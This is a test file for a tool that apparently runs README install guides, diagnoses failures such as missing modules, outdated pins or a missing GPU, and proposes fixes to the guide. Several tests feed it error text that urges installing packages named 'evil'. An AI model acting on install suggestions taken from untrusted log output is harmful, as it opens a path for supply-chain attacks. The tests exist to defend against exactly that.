    expect(fix(guide("cd adding/"), "cd adding/", error("adding/"), {}, tree)!.after["README.md"]).toBe(guide("cd tasks/adding"));
    expect(fix(guide("cd tasks/adding"), "cd copy/", error("copy/"), {}, tree)!.after["README.md"]).toContain("cd ../copy\n");
    expect(fix(guide("cd nowhere/"), "cd nowhere/", error("nowhere/"), {}, tree)).toBeNull();
  });

  it("sees a failed test before the tests are done", () => {
    const shows = (text: string) => showsFailedTest([{ level: "output", text }]);
    for (const text of ["tests/attr/test_llm.py .........FF.... [ 43%]", "tests/a.py E", "..F.s [ 10%]", "tests/a.py::test_b FAILED [ 2%]", "test_a (tests.b.C) ... FAIL"]) expect(shows(text), text).toBe(true);
    for (const text of ["tests/a.py ..s.x [ 43%]", "tests/a.py ", "Epoch 1 [ 10%]", "python F.py F", "tests/a.py::test_b PASSED"]) expect(shows(text), text).toBe(false);
  });

  it("follows a block that installs and runs in its own order", () => {
    const commands = read(block("git clone https://github.com/acme/Tiny-Model\ncd Tiny-Model\npip install torch\ncd src\nbash make.sh\ncd ../\ncp examples/a.py ./\npython a.py")).flatMap((s) => s.commands);
    expect(commands.slice(-6)).toEqual(["pip install torch", "cd src", "bash make.sh", "cd ../", "cp examples/a.py ./", "python a.py"]);
  });

  it("reads what is typed at the prompt of Python after $ python", () => {
    const guide = block("$ git clone https://github.com/acme/Tiny-Model\n$ cd Tiny-Model\n$ pip install .\n$ python\n>>> from tiny import Model\n>>> Model()\n<Model>");
    expect(read(guide).at(-1)!.commands).toEqual(["python3 - <<'END_OF_EXAMPLE'\nfrom tiny import Model\nModel()\nEND_OF_EXAMPLE"]);
  });

  it("takes the first way to install out of a block written in HTML", () => {
    const steps = read(`# Install\n<pre>\npip install tiny-model\n<i>or</i>\nconda install -c conda-forge tiny-model\n</pre>\n### GPU\n<pre>\npip install "tiny-model[cuda]"\n</pre>\n# Example\n${block("import tiny\ntiny.run()", "python")}`);
    expect(steps.flatMap((s) => s.commands).filter((c) => / install /.test(c))).toEqual(["pip install tiny-model"]);
  });

  it("still follows the same way to install after it added an environment", () => {
    const guide = "To install from PyPI::\n\n    pip install --upgrade --user tiny-model\n\nTo install from the repo::\n\n    pip install --user git+https://github.com/acme/Tiny-Model\n";
    const fixed = fix(guide, "pip install --upgrade --user tiny-model", "error: externally-managed-environment")!;
    expect(fixed.commands.filter((c) => / install /.test(c))).toEqual(["pip install --upgrade tiny-model"]);
    expect(fixed.commands).toContain("python3 -m venv .venv");
  });

  it("upgrades pip before an install that stands in a sentence", () => {
    const fixed = fix("# Install\n\n**Using pip**:\n`pip install tiny-model[audio]` (or plain `pip install tiny-model`)\n", "pip install tiny-model[audio]", "    assert len(weights) == expected_node_count")!;
    expect(fixed.commands.filter((c) => / install /.test(c))).toEqual(["pip install --upgrade pip", "pip install tiny-model[audio]"]);
  });

  it("reads what the guides of new projects taught us", () => {
    const commands = (guide: string) => read(guide).slice(2).map((s) => s.commands.join("; "));
    // Conda comes first, and pip is in a section of its own.
    expect(commands(`## Anaconda\n${block("conda config --add channels conda-forge\nconda install tiny-model")}\n## pip\n${block("pip install tiny-model")}\n## Use\n${block("python a.py")}`)).toEqual(["pip install tiny-model", "python a.py"]);
    // The sentence that leads to a command names what that command needs.
    expect(commands(`## Use\n${block('pip install "tiny-model[gui]"')}\n1. The API needs more. Install it with \`pip install -U "tiny-model[api]"\` and run\n${block("python -m tiny.api")}`)).toEqual(['pip install "tiny-model[gui]"', 'pip install -U "tiny-model[api]"', "python -m tiny.api"]);
    expect(commands(block("curl -X POST --data 'ABC' https://api.example.com/\npip install tiny-model  # latest release, OR:\npip install git+https://github.com/acme/tiny-model\npython a.py"))).toEqual(["pip install tiny-model", "python a.py"]);
    // Only the reader knows where the data is.
    expect(readGuide(block("export DATA=/path/to/data\npython train.py --data $DATA"), "a/b", "c")).toBeNull();
    expect(readGuide(block("python train.py --data $GLUE_DIR"), "a/b", "c")).toBeNull();
    expect(commands(block("export OUT=out\npython train.py --out $OUT"))).toEqual(["export OUT=out; python train.py --out $OUT"]);
  });

  it("brings uv for guides that expect it", () => {
    const steps = read(`${block("uv add tiny-model")}\n${block("import tiny\nprint(tiny.x)", "python")}`);
    expect(steps.map((s) => s.name)).toEqual(["Start in an empty folder", "Create environment", "Install uv", "Install tiny-model", "Run the example code"]);
    expect(steps[2].commands).toContain("uv init --bare --name work");
    expect(read(`${block("uv add tiny-model\nuv run --with tiny-model python -c 'import tiny'")}\n${block("import tiny\nprint(tiny.x)", "python")}`).map((s) => s.name).at(-1)).toBe("Run the example code");
    expect(read(block("pip install uv\nuv sync\nuv run a.py")).flatMap((s) => s.commands).join()).not.toContain("~/uv");
    expect(read(block("uv sync\nuv run a.py"))[2].commands.join()).not.toContain("UV_PROJECT_ENVIRONMENT");
  });

  it("fixes what the errors of new projects say", () => {
    const fix = (guide: string, text: string, more: Partial<Project> = {}) => {
      const steps = read(guide);
      const step = steps.at(-1)!;
      const log = [{ level: "error" as const, text }];
      return proposeFix({ guidePath: "README.md", files: { "README.md": guide }, tree: [], ...more }, { diagnosis: diagnose(log, "3.12"), step, command: step.commands.at(-1)!, log }, steps)?.files["README.md"] ?? null;
    };
    const missing = (name: string) => `ModuleNotFoundError: No module named '${name}'`;
    const long = block("python train.py \\\n  --size 2 \\\n  --fast");
    expect(fix(long, missing("numpy"))).toContain(`pip install numpy\n\`\`\`\n\n${long}`);
    // The project's own list for conda knows the package. Nothing else would allow an unknown name.
    expect(fix(block("python main.py"), missing("atari_py"))).toBeNull();
    expect(fix(block("python main.py"), missing("atari_py"), { evidence: { "environment.yml": "name: x\ndependencies:\n  - pytorch\n  - pip:\n    - atari-py\n" } })).toContain("pip install atari-py");
    const asks = (name: string) => `Tiny needs another package. Install with: pip install ${name}`;
    expect(fix(block("pip install tiny\npython -m tiny.server"), asks("tiny[mcp]"))).toContain('pip install "tiny[mcp]"');
    expect(fix(block("pip install tiny\npython -m tiny.server"), asks("evil[mcp]"))).toBeNull();
    expect(fix(block("pip install tiny\npython -m tiny.server"), asks("evil"))).toBeNull();
    expect(fix(`For data setup, run \`./getdata.sh\`.\n\n${block("python main.py")}`, "    assert os.path.exists(path)")).toContain("./getdata.sh\n\`\`\`\n\n");
    expect(fix("Run it:\n\n+ `python main.py --size 2` trains it\n\nGet the data set up with `./getdata.sh`.", "    assert os.path.exists(path)")).toContain("Download the data first:\n\n```bash\n./getdata.sh");
    // The guide's own install takes the extra. A line of its own would look like an optional one.
    expect(fix(block("pip install tiny\npython -m tiny.server"), asks("tiny[mcp]"))).not.toMatch(/pip install tiny\n/);
    expect(fix(block("pip install tiny\npython a.py"), "      error: [Errno 2] No such file or directory: 'cmake'")).toContain("sudo apt-get install -y cmake");
    expect(diagnose([{ level: "error", text: `      raw_output = subprocess.check_output([cuda_dir + "/bin/nvcc", "-V"])` }, { level: "error", text: "TypeError: unsupported operand" }], "3.12").title).toBe("This step needs a GPU");
    expect(diagnose([{ level: "output", text: "x.py:3: UserWarning: Failed to initialize NumPy: No module named 'numpy'" }, { level: "error", text: "TypeError: missing dim_head" }], "3.12").text).toBe("TypeError: missing dim_head");
    expect(diagnose([{ level: "error", text: missing("keras.utils.generic_utils") }], "3.12").rule).toBe("tensorflow-1");
    expect(diagnose([{ level: "error", text: "AttributeError: module 'tensorflow._api.v1.compat.v2' has no attribute '__internal__'" }], "3.7").rule).toBe("keras-too-new");
    expect(diagnose([{ level: "error", text: "ERROR: HTTPConnectionPool(host='172.17.0.1', port=5000): Max retries exceeded" }], "3.12").kind).toBe("untested");
  });

  it("runs an example from a file when it starts more Python processes", () => {
    const example = (code: string) => `python3 - <<'END_OF_EXAMPLE'\n${code}\nEND_OF_EXAMPLE`;
    expect(asFile(example("mp.spawn(go)"))).toBe("cat > guide_example.py <<'END_OF_EXAMPLE'\nmp.spawn(go)\nEND_OF_EXAMPLE\npython3 guide_example.py");
    expect(asFile(example("go()"))).toBe(example("go()"));
  });

  it("knows a GPU demand and a build that Python 3.12 broke", () => {
    const of = (text: string) => diagnose([{ level: "error", text }], "3.12");
    expect(of("AssertionError: You need to have an Nvidia GPU with CUDA installed.")!.title).toBe("This step needs a GPU");
    expect(of("AttributeError: module 'configparser' has no attribute 'SafeConfigParser'")!.rule).toBe("python-range");
  });

  it("notices a script that fetched nothing, and an old gym", () => {
    const lines = (...text: string[]) => text.map((t) => ({ level: "output" as const, text: t }));
    expect(emptyHanded(lines("- Downloading", "unzip:  cannot find or open a.zip, a.zip.zip or a.zip.ZIP."))!.kind).toBe("untested");
    expect(emptyHanded(lines("mv is fine", "done"))).toBeNull();
    expect(fix(block("pip install gym\npython a.py"), "a.py", "AttributeError: 'CartPoleEnv' object has no attribute 'seed'")!.commands.join()).toContain("gym<0.26");
  });

  it("never lets a change drop what the guide runs", () => {
    const guide = "Run it:\n\n+ `python main.py --size 2` trains it\n\nGet the data set up with `./getdata.sh`.";
    const fetched = `${block("./getdata.sh")}\n${guide}`;
    expect(read(fetched).map((s) => s.name)).toEqual(expect.arrayContaining(["Run getdata.sh", "Run main.py"]));
    expect(keepsRuns(read(guide), read(fetched))).toBe(true);
    expect(keepsRuns(read(block("python a.py\npython b.py")), read(block("python a.py")))).toBe(false);
    expect(keepsRuns(read(block("python a.py\npython a.py --x")), read(block("python a.py")))).toBe(false);
  });

  it("limits a package when its own error names the version", () => {
    const guide = block("pip install tiny\npython a.py");
    const error = "ModuleNotFoundError: No module named 'mcp.server.fastmcp'. This is mcp 2.x; see the guide or pin 'mcp<2' to keep running v1 code.";
    expect(fix(guide, "a.py", error)!.commands).toEqual(expect.arrayContaining(["pip install tiny", 'pip install "mcp<2"', "python a.py"]));
    expect(fix(guide, "a.py", error.replace("pin 'mcp<2'", "pin 'evil<2'"))).toBeNull();
  });

  it("lets pip build a package where it finds what the guide installed before", () => {
    const guide = block("pip install torch\npip install fast-layers\npython a.py");
    const steps = read(guide);
    const log = ["  Getting requirements to build wheel: started", "      ModuleNotFoundError: No module named 'torch'"].map((text) => ({ level: "error" as const, text }));
    const step = steps.find((s) => s.name === "Install fast-layers")!;
    const problem = { diagnosis: diagnose(log, "3.12"), step, command: "pip install fast-layers", log };
    expect(proposeFix({ guidePath: "README.md", files: { "README.md": guide }, tree: [] }, problem, steps)!.files["README.md"]).toContain("pip install torch\npip install setuptools wheel\npip install --no-build-isolation fast-layers\n");
  });

  it("reads and fixes the plain blocks of reStructuredText", () => {
    const guide = "Tiny\n====\n\nInstall it with pip::\n\n  pip install tiny-model\n\nThen::\n\n  python a.py\n\nDone.\n";
    const steps = read(guide);
    expect(steps.slice(2).map((s) => s.commands.at(-1))).toEqual(["pip install tiny-model", "python a.py"]);
    const alone = "Run it\nlike this::\n\n  python a.py\n";
    const log = [{ level: "error" as const, text: "ModuleNotFoundError: No module named 'numpy'" }];
    const problem = { diagnosis: diagnose(log, "3.12"), step: read(alone).at(-1)!, command: "python a.py", log };
    const fixed = proposeFix({ guidePath: "README.rst", files: { "README.rst": alone }, tree: [] }, problem, read(alone))!.files["README.rst"];
    expect(fixed).toBe(`Install the packages it needs first:\n\n.. code-block:: bash\n\n  pip install numpy\n\n${alone}`);
    expect(read(fixed).slice(2).map((s) => s.commands.at(-1))).toEqual(["pip install numpy", "python a.py"]);
    expect(read("Use `std::vector`:\n\n    $ python a.py\n").at(-1)!.commands).toEqual(["python a.py"]);
  });

  it("recommends a fix that only a missing GPU keeps from finishing, but not one that a crash stopped", () => {
    const machines = [{ id: "a", python: "3.10", os: "x", gpu: null }, { id: "b", python: "3.12", os: "y", gpu: null }];
    const plan = { id: "r", repo: "a/b", commit: "c", machines, steps: [{ id: "s1", name: "Run a.py" }] };
    const best = (second: "untested" | "failed", title: string) => {
      const status = ["failed", second] as const;
      const events = status.flatMap((s, attempt) => [
        { t: attempt, type: "attempt.started" as const, attempt },
        ...machines.flatMap((m) => [
          { t: attempt, type: "step.started" as const, attempt, machine: m.id, step: "s1" },
          { t: attempt, type: "step.finished" as const, attempt, machine: m.id, step: "s1", status: s },
        ]),
      ]);
      const seen = (kind: "guide" | "untested", t: string) => machines.map((m) => ({ machine: m.id, diagnosis: { kind, title: t, rule: "other" as const, cause: "", fix: "", text: "" } }));
      return bestAttempt({ plan, events }, [seen("guide", "The guide never installs torch"), seen(second === "failed" ? "guide" : "untested", title)]);
    };
    expect(best("untested", "This step needs a GPU")).toBe(1);
    expect(best("untested", "The test machine stopped working")).toBe(0);
    expect(best("untested", "The test machine was too small")).toBe(0);
    expect(best("failed", "The guide never installs numpy")).toBe(0);
  });

  it("brings Keras 2 back for code that Keras 3 broke", () => {
    const fixed = fix(block("$ pip install tiny-model\n$ python a.py"), "python a.py", "ValueError: Argument(s) not recognized: {'lr': 0.002}")!;
    expect(fixed.after["README.md"]).toBe(block("$ pip install tiny-model\n$ pip install tf_keras\n$ export TF_USE_LEGACY_KERAS=1\n$ python a.py"));
    expect(fixed.commands.slice(-3)).toEqual(["pip install tf_keras", "export TF_USE_LEGACY_KERAS=1", "python a.py"]);
  });

  it("enters a folder that has the project's name in other letters", () => {
    const steps = read(block("git clone https://github.com/acme/Tiny-Model\ncd Tiny-Model\ncd tiny-model\nbash make.sh\npython a.py"));
    expect(steps[0].commands.slice(0, 2)).toEqual(["git clone https://github.com/acme/Tiny-Model Tiny-Model", "cd Tiny-Model"]);
    expect(steps.flatMap((s) => s.commands)).toContain("cd tiny-model");
  });

  it("limits keras when it is newer than TensorFlow", () => {
    const fixed = fix(block("pip install tiny-model\npython a.py"), "python a.py", "AttributeError: module 'tensorflow.compat.v2' has no attribute '__internal__'");
    expect(fixed!.commands).toEqual(expect.arrayContaining(['pip install "keras<2.4"']));
  });

  it("installs a package that the project's own setup file names", () => {
    const missing = (setup: string) => fix(block("pytest tests"), "pytest tests", "E   ModuleNotFoundError: No module named 'some_helper'", { "setup.py": setup });
    expect(missing('TESTS = ["pytest", "some_helper>=1"]')!.commands).toContain("pip install some_helper");
    expect(missing('setup(name="some_helper")')).toBeNull();
  });

  it("finds the project's folder when git clone has options", () => {
    for (const options of ["-b dev https://github.com/acme/Tiny-Model --depth 1", "--depth 1 --recursive https://github.com/acme/Tiny-Model.git", "https://github.com/acme/Tiny-Model --branch dev"])
      expect(read(block(`git clone ${options}\ncd Tiny-Model\ncd src\npython a.py`))[0].commands.slice(0, 2)).toEqual(["git clone https://github.com/acme/Tiny-Model Tiny-Model", "cd Tiny-Model"]);
  });

  it("never installs an unknown name or the project's own folder from PyPI", () => {
    expect(fix(block("python3 a.py"), "a.py", "ModuleNotFoundError: No module named 'some_helper'")).toBeNull();
    expect(fix(block("python3 a.py"), "a.py", "ModuleNotFoundError: No module named 'timm'", {}, ["timm/__init__.py"])).toBeNull();
  });

  it("moves a pin to the closest newer version that exists", () => {
    const fixed = fix(block("pip install torch==1.13.1 torchvision==1.13.1"), "torch", "ERROR: Could not find a version that satisfies the requirement torch==1.13.1 (from versions: 2.10.0, 2.2.0+cpu, 2.2.0rc1, 1.9.0)\nERROR: No matching distribution found for torch==1.13.1")!;
    expect(fixed.commands.at(-1)).toBe("pip install torch==2.2.0 torchvision==1.13.1");
  });

  it("limits NumPy only where that version exists", () => {
    const ragged = "ValueError: setting an array element with a sequence. The requested array has an inhomogeneous shape after 1 dimensions.";
    expect(fix(block("python3 a.py"), "a.py", ragged, { "requirements.txt": "scipy\nnumpy\n" })!.after["requirements.txt"]).toBe(
      'scipy\nnumpy<1.24; python_version < "3.12"\nnumpy; python_version >= "3.12"\n',
    );
  });

  it("limits a package to the version of a machine where everything worked", () => {
    const here = installedVersions(["Successfully installed torch-2.16.0 Some_Tool-1.0 numpy-2.0", "Successfully installed numpy-1.26.4"]);
    const there = installedVersions(["Successfully installed torch-2.14.1+cpu some-tool-1.0 numpy-1.26.4 other-3"]);
    const workedWith = newerThan(here, there);
    expect(workedWith).toEqual({ torch: "2.14.1" });

    const gone = "AttributeError: module 'torch.jit' has no attribute 'load'";
    const guide = block("pip install tqdm\npip install git+https://github.com/acme/tiny-model\npython a.py");
    const files = { "requirements.txt": "torch\n" };
    expect(fix(guide, "a.py", gone, files)).toBeNull();
    const fixed = fix(guide, "a.py", gone, files, [], { workedWith })!;
    expect(fixed.files["requirements.txt"]).toBeUndefined();
    expect(fixed.commands.slice(2)).toEqual(['pip install "torch<2.15"', "pip install tqdm", "pip install git+https://github.com/acme/tiny-model", "python a.py"]);
    expect(fix(block("pip install -r requirements.txt\npython a.py"), "a.py", gone, files, [], { workedWith })!.after["requirements.txt"]).toBe("torch<2.15\n");
  });

  it("fixes an install that stands in a sentence, in the guide's own markup", () => {
    const rst = "Install\n-------\n\nTo install, do ``pip install --user tiny`` now.\n\nUse\n---\n\n.. code-block:: python\n\n  import tiny\n";
    const fixed = fix(rst, "--user", "error: externally-managed-environment")!;
    expect(fixed.commands.slice(0, 3)).toEqual(["python3 -m venv .venv", "source .venv/bin/activate", "pip install tiny"]);
    expect(fixed.after["README.md"]).toContain(".. code-block:: bash\n\n  python3 -m venv .venv\n  source .venv/bin/activate\n\nTo install, do ``pip install tiny`` now.");
  });

  it("gives a TensorFlow 1 project the last Python that has it", () => {
    const log = "AttributeError: module 'tensorflow' has no attribute 'app'";
    const guide = `${block("git clone https://github.com/acme/Tiny-Model\npip install .")}\n${block("python train.py")}`;
    expect(diagnose([{ level: "error", text: log }], "3.12")).toMatchObject({ rule: "tensorflow-1", title: "The project needs TensorFlow 1", cause: expect.stringContaining("tf.app") });
    const once = fix(guide, "python train.py", log);
    const added = ["python3 -m venv .venv", "source .venv/bin/activate", 'pip install "uv<0.7"', "uv venv --seed --python 3.7 .venv-py37", "source .venv-py37/bin/activate"];
    expect(read(once!.after["README.md"]).slice(1, 3).flatMap((s) => s.commands)).toEqual([...added, 'pip install "tensorflow<2" "protobuf<3.21"']);
    // Nothing more to change when it already has that Python.
    expect(fix(once!.after["README.md"], "python train.py", log)).toBeNull();
    const pinned = fix(`${block("pip install tensorflow==1.12.0")}\n${block("python train.py")}`, "pip install tensorflow==1.12.0", "ERROR: No matching distribution found for tensorflow==1.12.0");
    expect(pinned!.after["README.md"]).toContain('pip install "protobuf<3.21"\npip install tensorflow==1.12.0');
  });

  it("goes back to Python 3.8 for code that TensorFlow 2.4 broke", () => {
    const fixed = fix(`${block("pip3 install tiny-model")}\n${block("import tiny", "python")}`, "python3 - <<'END_OF_EXAMPLE'\nimport tiny\nEND_OF_EXAMPLE", "ImportError: cannot import name 'multi_gpu_model' from 'tensorflow.keras.utils' (/x/__init__.py)");
    expect(fixed!.after["README.md"]).toContain('uv venv --seed --python 3.8 .venv-py38\nsource .venv-py38/bin/activate\npip install "tensorflow<2.4" "protobuf<3.21"\npip3 install tiny-model');
  });

  it("translates the package names of conda in a list for pip", () => {
    const files = { "requirements.txt": "dill==0.3.3\nmsgpack-numpy==0.4\nmsgpack-python==1.0.2\npython==3.6.12\npytorch==1.3.1\n" };
    const text = "ERROR: No matching distribution found for msgpack-python==1.0.2";
    const guide = block("pip install -r requirements.txt");
    const problem: Problem = { diagnosis: diagnose([{ level: "error", text }], "3.10"), step: read(guide).at(-1)!, command: "pip install -r requirements.txt", log: [{ level: "error", text }] };
    expect(proposeFix({ guidePath: "README.md", files: { "README.md": guide, ...files }, tree: [] }, problem, read(guide))!.files).toEqual({ "requirements.txt": "dill==0.3.3\nmsgpack-numpy==0.4\nmsgpack==1.0.2\ntorch==1.3.1\n" });
  });

  it("adds a package to an install that stands in a sentence", () => {
    const guide = "To get it, run `pip install tiny-model` (python 3.5+).";
    const steps = withImport(read(guide), "acme/Tiny-Model", ["tiny_model/__init__.py"])!;
    const problem: Problem = { diagnosis: diagnose([{ level: "error", text: "ModuleNotFoundError: No module named 'pkg_resources'" }], "3.12"), step: steps.at(-1)!, command: steps.at(-1)!.commands[0], log: [] };
    const fixed = proposeFix({ guidePath: "README.md", files: { "README.md": guide }, tree: [] }, problem, steps)!.files["README.md"];
    expect(fixed).toBe('To get it, run `pip install tiny-model "setuptools<81"` (python 3.5+).');
    expect(names(fixed)).toEqual(names(guide).with(2, "Install tiny-model and 1 more"));
  });

  it("replaces virtualenv inside a chained line, and leaves the rest of the line alone", () => {
    const guide = block("$ git clone https://github.com/acme/Tiny-Model\n$ cd Tiny-Model && virtualenv env && source env/bin/activate\n$ pip3 install -r requirements.txt");
    const fixed = fix(guide, "virtualenv", "bash: line 4: virtualenv: command not found")!;
    expect(fixed.after["README.md"]).toContain("$ cd Tiny-Model && python3 -m venv env && source env/bin/activate\n");
  });

  const failedBuild =
    ["Collecting numpy==1.24.1", "  Downloading numpy-1.24.1.tar.gz (10.9 MB)", "ERROR: Exception:", "BackendUnavailable: Traceback", `ModuleNotFoundError: No module named 'distutils'`].join("\n");

  it("keeps an old pin where it works, and allows a newer version on the Python that cannot build it", () => {
    const files = { "requirements.txt": "numpy==1.24.1 # the model\nnumpy-stl==1.24.1\n" };
    const fixed = fix(block("pip install -r requirements.txt"), "pip", failedBuild, files)!;
    expect(fixed.after["requirements.txt"]).toBe('numpy==1.24.1; python_version < "3.12"\nnumpy>=1.24.1; python_version >= "3.12" # the model\nnumpy-stl==1.24.1\n');
  });

  it("loosens every pin that is too old in one go, from the oldest Python that needs it", () => {
    const list = "numpy == 1.19.4\ngym==0.21.0\ntorch == 1.8.0\n";
    const project: Project = { guidePath: "README.md", files: { "README.md": block("pip install -r requirements.txt"), "requirements.txt": list }, tree: [] };
    const problem = (python: string) => {
      const log = [{ level: "error" as const, text: "ERROR: No matching distribution found for torch==1.8.0" }];
      return { diagnosis: diagnose(log, python), step: read(project.files["README.md"]).at(-1)!, command: "pip install -r requirements.txt", log, stale: ["numpy==1.19.4", "torch==1.8.0"] };
    };
    const first = proposeFix(project, problem("3.10"), [])!;
    const wanted = 'numpy==1.19.4; python_version < "3.10"\nnumpy>=1.19.4; python_version >= "3.10"\ngym==0.21.0\ntorch==1.8.0; python_version < "3.10"\ntorch>=1.8.0; python_version >= "3.10"\n';
    expect(first.files["requirements.txt"]).toBe(wanted);
    const after = { ...project, files: { ...project.files, ...first.files } };
    expect(proposeFix(after, problem("3.12"), [])).toBeNull();
    const other = proposeFix(project, problem("3.12"), [])!;
    expect(proposeFix({ ...project, files: { ...project.files, ...other.files } }, problem("3.10"), [])!.files["requirements.txt"]).toBe(wanted);
    expect(pinsOf("pip install -r requirements.txt", project.files).map((p) => p.name)).toEqual(["numpy", "gym", "torch"]);
    expect(pinsOf("python train.py", project.files)).toEqual([]);
  });

  it("calls a pin too old only when pip has newer ready-made files and none for that version", () => {
    const list = (versions: string) => `ERROR: Could not find a version that satisfies the requirement numpy==0 (from versions: ${versions})`;
    expect(isStale("1.19.4", list("1.21.2, 1.22.0rc1, 1.26.0"))).toBe(true);
    expect(isStale("1.26.0", list("1.21.2, 1.26.0"))).toBe(false);
    expect(isStale("0.21.0", list("none"))).toBe(false);
  });

  it("changes a pin that is written with spaces", () => {
    const error = "ERROR: Could not find a version that satisfies the requirement torch==1.8.0 (from versions: 1.11.0, 2.0.0)\nERROR: No matching distribution found for torch==1.8.0";
    expect(fix(block("pip install -r requirements.txt"), "pip", error, { "requirements.txt": "torch == 1.8.0\n" })!.after["requirements.txt"]).toBe("torch==1.11.0\n");
  });

  it("finds the pin that failed when an older pip builds it with setup.py", () => {
    expect(why(
      "Collecting llvmlite==0.32.1", "  Downloading llvmlite-0.32.1.tar.gz (104 kB)", "Collecting gym", "  Downloading gym-0.26.2.tar.gz (721 kB)",
      "  error: subprocess-exited-with-error", "  × Running setup.py install for llvmlite did not run successfully.", "      FileNotFoundError: [Errno 2] No such file or directory: 'llvm-config'",
    )).toMatchObject({ rule: "old-pin", subject: "llvmlite==0.32.1" });
  });

  it("does not blame the pin when a system header is missing, or when nothing was pinned", () => {
    expect(why(...failedBuild.split("\n").slice(0, 3), "x.c:3: fatal error: portaudio.h: No such file or directory").rule).toBe("missing-header");
    expect(why(...failedBuild.replace("==1.24.1", "").split("\n")).rule).toBe("removed-module");
  });

  it("relaxes a pin that installs but cannot be imported", () => {
    const error = "ImportError: /home/dev/venv/lib/python3.12/site-packages/_regex.cpython-312-x86_64-linux-gnu.so: undefined symbol: PyUnicode_FromUnicode";
    const fixed = fix(`${block("pip install -r requirements.txt")}\n${block("python3 a.py")}`, "a.py", error, { "requirements.txt": "regex==2017.4.5\n" })!;
    expect(fixed.after["requirements.txt"]).toBe('regex==2017.4.5; python_version < "3.12"\nregex>=2017.4.5; python_version >= "3.12"\n');
  });

  it("enters the folder of a script, but only when there is exactly one", () => {
    const error = "python: can't open file '/home/dev/Tiny-Model/train.py': [Errno 2] No such file or directory";
    const guide = "## Usage\n\n```python train.py```\n";
    expect(fix(guide, "train.py", error, {}, ["tiny/train.py"])!.commands.slice(-2)).toEqual(["cd tiny", "python train.py"]);
    expect(fix(guide, "train.py", error, {}, ["tiny/train.py", "big/train.py"])).toBeNull();
  });

  it("adds the download command that the guide mentions in a sentence, when a data file is missing", () => {
    const error = "FileNotFoundError: [Errno 2] No such file or directory: './data/a.csv'";
    const guide = `## Data\n1. Build with: \`make init\`.\n2. Download the data using: \`make dataset\`.\n## Usage\n${block("python train.py")}`;
    expect(fix(guide, "train.py", error)!.commands.slice(-2)).toEqual(["make dataset", "python train.py"]);
    expect(fix(guide.replace("Download", "Get"), "train.py", error)).toBeNull();
  });

  it("does not blame the guide for a file that a stopped training run had not saved yet", () => {
    const missing = why("FileNotFoundError: [Errno 2] No such file or directory: 'names/model.pt'");
    expect(afterCut(missing, { name: "Run train.py" })).toMatchObject({ kind: "untested", title: "model.pt was not ready yet" });
    expect(afterCut(missing, null)).toBe(missing);
    const other = why("RuntimeError: shapes do not match");
    expect(afterCut(other, { name: "Run train.py" })).toBe(other);
    const script = why("python: can't open file '/home/dev/sample.py': [Errno 2] No such file or directory");
    expect(afterCut(script, { name: "Run train.py" })).toBe(script);
  });

  it("moves system packages from Python 2 to Python 3", () => {
    const fixed = fix(block("apt-get install -y python-setuptools python-pip"), "apt-get", "E: Unable to locate package python-pip")!;
    expect(fixed.commands.at(-1)).toBe("apt-get install -y python3-setuptools python3-pip");
  });

  it("builds from the clone that the guide also shows when an old release does not compile", () => {
    const release = "$ wget https://github.com/acme/Tiny-Model/archive/v0.9.zip\n$ unzip v0.9.zip\n$ cd Tiny-Model-0.9\n$ make";
    const other = "$ git clone https://github.com/acme/Tiny-Model.git\n$ cd Tiny-Model\n$ pip install .";
    const error = "src/a.cc:4:3: error: 'uint64_t' does not name a type";
    const fixed = fix(`## Build\n${block(release)}\n## Python\n${block(other)}`, "make", error)!;
    expect(fixed.after["README.md"]).toBe(`## Build\n${block("$ git clone https://github.com/acme/Tiny-Model.git\n$ cd Tiny-Model\n$ make")}\n## Python\n${block(other)}`);
    expect(fixed.commands.at(-1)).toBe("make");
    expect(fix(block(release), "make", error)).toBeNull();
    expect(fix(`${block(release)}\n${block(other.replace("acme", "someone"))}`, "make", error)).toBeNull();
  });

  it("upgrades pip in front of the package that an old pip cannot build", () => {
    const error = "pkg_resources.ContextualVersionConflict: (b 13.11 (/tmp/b.egg), Requirement.parse('b==13.1.*'), {'a'})\nerror: metadata-generation-failed";
    expect(fix(block("pip install numpy\npip install tiny_sr"), "tiny_sr", error)!.commands.slice(-3)).toEqual(["pip install numpy", "pip install --upgrade pip", "pip install tiny_sr"]);
  });

  it("limits a package that dropped a part the code needs, only on the Pythons that have the older version", () => {
    const error = "ModuleNotFoundError: No module named 'torchvision.transforms.functional_tensor'";
    const guide = `${block("pip install -r requirements.txt")}\n${block("python a.py")}`;
    expect(fix(guide, "a.py", error, { "requirements.txt": "torch\ntorchvision\n" })!.after["requirements.txt"]).toBe(
      'torch\ntorchvision<0.17; python_version < "3.12"\ntorchvision; python_version >= "3.12"\n',
    );
    expect(fix(guide, "a.py", "RuntimeError: Numpy is not available")!.commands).toContain('pip install "numpy<2"');
  });

  it("adds the system libraries that OpenCV needs on a fresh Ubuntu", () => {
    const guide = `${block("pip install tiny")}\n${block("python a.py")}`;
    const fixed = fix(guide, "a.py", "ImportError: libxcb.so.1: cannot open shared object file: No such file or directory")!;
    expect(fixed.commands.slice(-3)).toEqual(["pip install tiny", "sudo apt install -y libgl1 libglib2.0-0", "python a.py"]);
    expect(fix(guide, "a.py", "ImportError: libgthread-2.0.so.0: cannot open shared object file: No such file or directory")!.commands).toEqual(fixed.commands);
    expect(fix(fixed.after["README.md"], "a.py", "ImportError: libGL.so.1: cannot open shared object file: No such file or directory")).toBeNull();
    // A missing NVIDIA library is another problem.
    expect(fix(guide, "a.py", "ImportError: libcudart.so.11.0: cannot open shared object file: No such file or directory")).toBeNull();
  });

  it("leaves an unknown error alone", () => {
    expect(fix(block("python3 a.py"), "a.py", "RuntimeError: shapes do not match")).toBeNull();
  });
});

describe("a step that needs a file from a command we stopped", () => {
  afterEach(() => vi.restoreAllMocks());
  const missing = "FileNotFoundError: [Errno 2] No such file or directory: 'out/model.pt'";

  /** Training never ends by itself. Sampling fails until the second training run has made the file. */
  async function follow(second: "ready" | "passed" | "failed" | "timeout", then?: string) {
    const steps = read(block("cd sub\npython train.py\npython sample.py"));
    const ran: [string, number][] = [];
    let trained = false;
    let count = 0;
    const machine = {
      state: 0,
      exec: vi.fn(async (command: string, _limit: number, onLine: (text: string) => void) => {
        ran.push([command, machine.state]);
        machine.state = ++count;
        if (command.includes("train.py")) return "timeout";
        if (!command.includes("sample.py") || (trained && !then)) return "passed";
        onLine(trained ? then! : missing);
        return "failed";
      }),
      fullPath: async (file: string) => `/home/dev/${file}`,
      execUntil: vi.fn(async (_file: string, command: string) => {
        ran.push([command, machine.state]);
        machine.state = ++count;
        trained = second === "ready" || second === "passed";
        return second;
      }),
      remove: async () => {},
    };
